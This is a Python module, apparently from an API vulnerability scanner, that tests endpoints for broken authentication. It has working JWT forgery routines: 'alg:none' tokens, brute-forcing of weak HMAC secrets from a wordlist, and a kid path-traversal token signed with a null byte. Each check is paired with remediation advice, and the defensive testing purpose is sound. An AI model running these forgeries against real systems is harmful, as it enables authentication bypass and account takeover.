from typing import List
import base64
import json
from .base import ScanModule, ScanContext, ModuleFinding


def _b64url_decode(segment: str) -> bytes:
    padded = segment + "=" * (-len(segment) % 4)
    return base64.urlsafe_b64decode(padded)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


class BrokenAuthModule(ScanModule):
    key = "broken_auth"
    name = "Broken Authentication"
    owasp_category = "API2:2023 Broken Authentication"

    async def run(self, ctx: ScanContext, endpoint) -> List[ModuleFinding]:
        findings: List[ModuleFinding] = []
        if not ctx.headers and not ctx.cookies and not ctx.httpx_auth:
            # No auth configured for this target at all - nothing meaningful to compare.
            return findings

        url = self.build_url(ctx.base_url, endpoint.path)

        try:
            no_auth_resp = await ctx.client.request(endpoint.method, url)
        except Exception:
            return findings

        if no_auth_resp.status_code == 200:
            req_ev, resp_ev = self.format_evidence(f"{endpoint.method} {url} (no credentials sent)", no_auth_resp)
            findings.append(ModuleFinding(
                title=f"Endpoint accessible without authentication: {endpoint.method} {endpoint.path}",
                severity="Critical",
                owasp_category=self.owasp_category,
                description=(
                    f"During security assessment, we observed that the endpoint "
                    f"{endpoint.method} {endpoint.path} returned an HTTP 200 response "
                    f"even when no authentication credentials were supplied, despite the "
                    f"endpoint being expected to require authentication for this target."
                ),
                impact=(
                    "Unauthenticated users may be able to access protected functionality "
                    "or data, resulting in a complete bypass of the access control model "
                    "for this endpoint."
                ),
                remediation=(
                    "Ensure the authentication middleware/gateway rejects unauthenticated "
                    "requests to this endpoint with HTTP 401 before any business logic executes, "
                    "and add automated tests to prevent regression."
                ),
                endpoint_method=endpoint.method,
                endpoint_path=endpoint.path,
                references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/"],
                cvss_score="9.1 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                evidence_request=req_ev,
                evidence_response=resp_ev,
            ))

        # malformed/expired-looking token check
        tampered_headers = dict(ctx.headers)
        if "Authorization" in tampered_headers:
            tampered_headers["Authorization"] = "Bearer invalid.tampered.token"
            try:
                tampered_resp = await ctx.client.request(endpoint.method, url, headers=tampered_headers)
                if tampered_resp.status_code == 200:
                    req_ev, resp_ev = self.format_evidence(f"{endpoint.method} {url} (tampered bearer token)", tampered_resp)
                    findings.append(ModuleFinding(
                        title=f"Endpoint accepts a malformed/invalid token: {endpoint.method} {endpoint.path}",
                        severity="Critical",
                        owasp_category=self.owasp_category,
                        description=(
                            f"During security assessment, we observed that the endpoint "
                            f"{endpoint.method} {endpoint.path} returned an HTTP 200 response "
                            f"when supplied with a syntactically invalid bearer token, suggesting "
                            f"that token signature/expiry validation is not being enforced."
                        ),
                        impact="An attacker may be able to forge or reuse invalid tokens to gain unauthorized access.",
                        remediation="Validate JWT/token signature, issuer, audience, and expiry on every request before granting access.",
                        endpoint_method=endpoint.method,
                        endpoint_path=endpoint.path,
                        references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/"],
                        cvss_score="9.1 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
                        evidence_request=req_ev,
                        evidence_response=resp_ev,
                    ))
            except Exception:
                pass

        findings += await self._check_jwt_alg_none(ctx, endpoint)
        findings += await self._check_jwt_weak_secret(ctx, endpoint)
        findings += await self._check_jwt_algorithm_and_expiry(ctx, endpoint)
        findings += await self._check_jwt_kid_path_traversal(ctx, endpoint)

        return findings

    async def _check_jwt_alg_none(self, ctx: ScanContext, endpoint) -> List[ModuleFinding]:
        """The 'alg: none' JWT attack: a real, currently-valid token is
        decoded (no signature verification needed - we already have a
        legitimately-issued token from the target's own auth config), its
        header is rewritten to claim no signature is used, and the
        signature segment is dropped entirely. Some JWT libraries honor the
        'none' algorithm and skip verification altogether if the token
        claims to use it - a well-known, high-impact, broadly-applicable
        forgery technique (see crAPI's JWT challenge). This only works if a
        real bearer JWT is available from the target's resolved auth."""
        findings: List[ModuleFinding] = []
        auth_header = ctx.headers.get("Authorization", "")
        if not auth_header.startswith("Bearer "):
            return findings

        token = auth_header[len("Bearer "):]
        parts = token.split(".")
        if len(parts) != 3:
            return findings  # not a JWT (or already malformed) - nothing to forge from

        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload = _b64url_decode(parts[1])  # keep payload bytes as-is, don't need to parse it
        except Exception:
            return findings

        header["alg"] = "none"
        forged_header = _b64url_encode(json.dumps(header).encode())
        forged_payload = _b64url_encode(payload)
        forged_token = f"{forged_header}.{forged_payload}."  # empty signature segment

        url = self.build_url(ctx.base_url, endpoint.path)
        forged_headers = dict(ctx.headers)
        forged_headers["Authorization"] = f"Bearer {forged_token}"

        try:
            resp = await ctx.client.request(
                endpoint.method, url, headers=forged_headers, cookies=ctx.cookies,
                params=ctx.query_params, auth=ctx.httpx_auth,
            )
        except Exception:
            return findings

        if resp.status_code == 200:
            req_ev, resp_ev = self.format_evidence(f"{endpoint.method} {url} (alg:none forged token)", resp)
            findings.append(ModuleFinding(
                title=f"JWT 'alg:none' forgery accepted: {endpoint.method} {endpoint.path}",
                severity="Critical",
                owasp_category=self.owasp_category,
                description=(
                    f"During security assessment, we observed that {endpoint.method} {endpoint.path} "
                    f"returned an HTTP 200 response when presented with a JWT whose header was rewritten "
                    f"to claim the 'none' algorithm and whose signature was removed entirely, using the "
                    f"same subject/claims as a legitimately-issued token. This means the server is not "
                    f"enforcing that tokens are actually signed."
                ),
                impact=(
                    "An attacker who can read or guess a token's payload (e.g. a user ID/email claim) can "
                    "forge a completely valid-looking token for ANY user without knowing any secret key, "
                    "resulting in full account takeover across the platform."
                ),
                remediation=(
                    "Explicitly configure the JWT verification library to accept only the expected signing "
                    "algorithm(s) (e.g. RS256) and explicitly reject tokens using 'none' or any other "
                    "algorithm - never derive the verification algorithm from the token's own header."
                ),
                endpoint_method=endpoint.method,
                endpoint_path=endpoint.path,
                references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/",
                            "https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/"],
                cvss_score="9.8 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                evidence_request=req_ev,
                evidence_response=resp_ev,
            ))

        return findings

    async def _check_jwt_weak_secret(self, ctx: ScanContext, endpoint) -> List[ModuleFinding]:
        """Brute-forces the HMAC signing secret from a real token using a
        wordlist of common weak secrets. If we can re-sign a token with the
        same secret the server uses, we can forge arbitrary payloads (e.g.
        escalate role, change user ID) - a critical, underappreciated gap
        in many in-house JWT implementations."""
        findings: List[ModuleFinding] = []
        auth_header = ctx.headers.get("Authorization", "")
        if not auth_header.startswith("Bearer "):
            return findings

        token = auth_header[len("Bearer "):]
        parts = token.split(".")
        if len(parts) != 3:
            return findings

        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload_bytes = _b64url_decode(parts[1])
        except Exception:
            return findings

        alg = header.get("alg", "")
        if not alg.startswith("HS"):
            return findings  # only HMAC algorithms are susceptible to secret brute-forcing

        import hmac as _hmac, hashlib as _hashlib

        HASH_MAP = {"HS256": _hashlib.sha256, "HS384": _hashlib.sha384, "HS512": _hashlib.sha512}
        hash_fn = HASH_MAP.get(alg)
        if not hash_fn:
            return findings

        signing_input = f"{parts[0]}.{parts[1]}".encode()
        expected_sig = _b64url_decode(parts[2])

        WEAK_SECRETS = [
            "secret", "password", "changeme", "123456", "qwerty",
            "admin", "test", "jwt", "token", "key", "private",
            "", "null", "undefined", "your-256-bit-secret",
        ]

        for candidate in WEAK_SECRETS:
            try:
                sig = _hmac.new(candidate.encode(), signing_input, hash_fn).digest()
                if _hmac.compare_digest(sig, expected_sig):
                    url = self.build_url(ctx.base_url, endpoint.path)
                    req_ev = f"JWT secret cracked: '{candidate}'\nOriginal token header: {json.dumps(header)}"
                    resp_ev = f"No HTTP request needed - cryptographic verification only."
                    findings.append(ModuleFinding(
                        title=f"JWT signed with weak/guessable secret ('{candidate}'): {endpoint.method} {endpoint.path}",
                        severity="Critical",
                        owasp_category=self.owasp_category,
                        description=(
                            f"During security assessment, we were able to determine that the "
                            f"JWT bearer token accepted by {endpoint.method} {endpoint.path} is "
                            f"signed with the secret '{candidate}', a trivially guessable value "
                            f"that appears in standard wordlists. An attacker who discovers this "
                            f"secret can forge tokens with arbitrary claims (any user ID, any role) "
                            f"without needing to compromise any user credentials."
                        ),
                        impact=(
                            "Full compromise of the authentication system - the attacker can impersonate "
                            "any user including administrators by issuing self-signed tokens."
                        ),
                        remediation=(
                            "Generate the JWT signing secret using a cryptographically secure random "
                            "number generator with at least 256 bits of entropy, store it in a secrets "
                            "vault (not in code or config files), and rotate it immediately now that "
                            "this exposure has been identified."
                        ),
                        endpoint_method=endpoint.method,
                        endpoint_path=endpoint.path,
                        references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/"],
                        cvss_score="9.8 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                        evidence_request=req_ev,
                        evidence_response=resp_ev,
                    ))
                    break  # found it - stop checking
            except Exception:
                continue

        return findings

    async def _check_jwt_algorithm_and_expiry(self, ctx: ScanContext, endpoint) -> List[ModuleFinding]:
        """Passively inspects the bearer JWT (no HTTP request needed) for:
        1. Weak algorithm: HS256 is symmetric — any party that can verify
           can also forge. RS256/ES256 (asymmetric) are required for APIs
           where the verifier and signer are separate parties.
        2. Excessive expiry: tokens valid for > 15 minutes are a session-
           hijacking risk. >24h tokens are effectively permanent credentials."""
        findings: List[ModuleFinding] = []
        auth_header = ctx.headers.get("Authorization", "")
        if not auth_header.startswith("Bearer "):
            return findings
        token = auth_header[len("Bearer "):]
        parts = token.split(".")
        if len(parts) != 3:
            return findings
        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload = json.loads(_b64url_decode(parts[1]))
        except Exception:
            return findings

        alg = header.get("alg", "")
        if alg == "HS256":
            findings.append(ModuleFinding(
                title=f"Weak JWT algorithm (HS256) detected on {endpoint.method} {endpoint.path}",
                severity="Medium",
                owasp_category=self.owasp_category,
                description=(
                    f"During security assessment, we observed that the JWT accepted by "
                    f"{endpoint.method} {endpoint.path} uses the HS256 (HMAC-SHA256) algorithm. "
                    f"HS256 uses a symmetric secret — any party that can verify tokens can also "
                    f"forge them. For APIs where the token issuer and verifier are separate "
                    f"(the standard case), an asymmetric algorithm (RS256 or ES256) should be "
                    f"used so only the issuer's private key can create valid tokens."
                ),
                impact="If the signing secret is compromised or weak, any attacker who obtains it can forge tokens for any user.",
                remediation="Migrate to RS256 or ES256. Store the private key in a secrets vault. Rotate the current HS256 secret immediately.",
                endpoint_method=endpoint.method, endpoint_path=endpoint.path,
                references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/"],
                cvss_score="5.9 (Medium) - CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N",
                evidence_request=f"JWT header: {json.dumps(header)}", evidence_response="(passive analysis — no HTTP request)",
            ))

        exp = payload.get("exp")
        iat = payload.get("iat")
        if exp and iat:
            lifetime_minutes = (exp - iat) / 60
            if lifetime_minutes > 15:
                severity = "High" if lifetime_minutes > 1440 else "Medium"
                findings.append(ModuleFinding(
                    title=f"JWT excessive expiry ({int(lifetime_minutes)}m) on {endpoint.method} {endpoint.path}",
                    severity=severity,
                    owasp_category=self.owasp_category,
                    description=(
                        f"During security assessment, we observed that the JWT accepted by "
                        f"{endpoint.method} {endpoint.path} has a lifetime of "
                        f"{int(lifetime_minutes)} minutes (recommended maximum: 10–15 minutes). "
                        f"A stolen token remains valid for the full remaining lifetime, giving an "
                        f"attacker a long window to act before the credential expires."
                    ),
                    impact="A stolen JWT — via XSS, logging, network interception, or insider access — can be reused for the full remaining lifetime.",
                    remediation="Set access token lifetime to 10–15 minutes. Use short-lived access tokens with a refresh-token flow rather than issuing long-lived tokens.",
                    endpoint_method=endpoint.method, endpoint_path=endpoint.path,
                    references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/"],
                    cvss_score=f"{'7.5 (High)' if severity == 'High' else '5.3 (Medium)'} - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                    evidence_request=f"JWT payload: exp={exp}, iat={iat}, lifetime={int(lifetime_minutes)}m",
                    evidence_response="(passive analysis — no HTTP request)",
                ))
        return findings

    async def _check_jwt_kid_path_traversal(self, ctx: ScanContext, endpoint) -> List[ModuleFinding]:
        """JWT 'kid' header path traversal: if the server reads the signing
        key from a file path specified in the JWT's 'kid' header without
        validation, pointing kid at /dev/null (empty file) and signing with
        a null byte (base64 'AA==') produces a valid token the server accepts.
        This is exactly the attack in crAPI's secret challenge."""
        findings: List[ModuleFinding] = []
        auth_header = ctx.headers.get("Authorization", "")
        if not auth_header.startswith("Bearer "):
            return findings
        token = auth_header[len("Bearer "):]
        parts = token.split(".")
        if len(parts) != 3:
            return findings
        try:
            header = json.loads(_b64url_decode(parts[0]))
            payload_bytes = _b64url_decode(parts[1])
        except Exception:
            return findings

        import hmac as _hmac, hashlib as _hashlib
        forged_header = dict(header)
        forged_header["alg"] = "HS256"
        forged_header["kid"] = "../../../../../../dev/null"

        enc_header = _b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode())
        enc_payload = _b64url_encode(payload_bytes)
        signing_input = f"{enc_header}.{enc_payload}".encode()
        null_secret = base64.b64decode("AA==")
        sig = _hmac.new(null_secret, signing_input, _hashlib.sha256).digest()
        forged_token = f"{enc_header}.{enc_payload}.{_b64url_encode(sig)}"

        url = self.build_url(ctx.base_url, endpoint.path)
        forged_headers = dict(ctx.headers)
        forged_headers["Authorization"] = f"Bearer {forged_token}"

        try:
            resp = await ctx.client.request(
                endpoint.method, url, headers=forged_headers,
                cookies=ctx.cookies, params=ctx.query_params,
            )
        except Exception:
            return findings

        if resp.status_code == 200:
            req_ev, resp_ev = self.format_evidence(f"{endpoint.method} {url} (kid=/dev/null, sig=null-byte)", resp)
            findings.append(ModuleFinding(
                title=f"JWT kid path traversal accepted: {endpoint.method} {endpoint.path}",
                severity="Critical",
                owasp_category=self.owasp_category,
                description=(
                    f"During security assessment, we observed that {endpoint.method} {endpoint.path} "
                    f"accepted a JWT whose 'kid' header was set to '../../../../../../dev/null' and "
                    f"signed with a null byte secret (base64 'AA=='). This means the server reads "
                    f"the signing key from the file path in the 'kid' header without sanitization, "
                    f"and /dev/null returns an empty file, which when used as the HMAC secret "
                    f"matches the null-byte signature."
                ),
                impact="Any attacker can forge a valid JWT for any user by pointing kid at /dev/null and signing with a null byte — complete authentication bypass.",
                remediation="Never use the 'kid' header value as a file path without strict allow-list validation. Prefer a key ID that maps to a pre-loaded key in memory, not a file read at verification time.",
                endpoint_method=endpoint.method, endpoint_path=endpoint.path,
                references=["https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/",
                            "https://portswigger.net/web-security/jwt/algorithm-confusion"],
                cvss_score="9.8 (Critical) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                evidence_request=req_ev, evidence_response=resp_ev,
            ))
        return findings
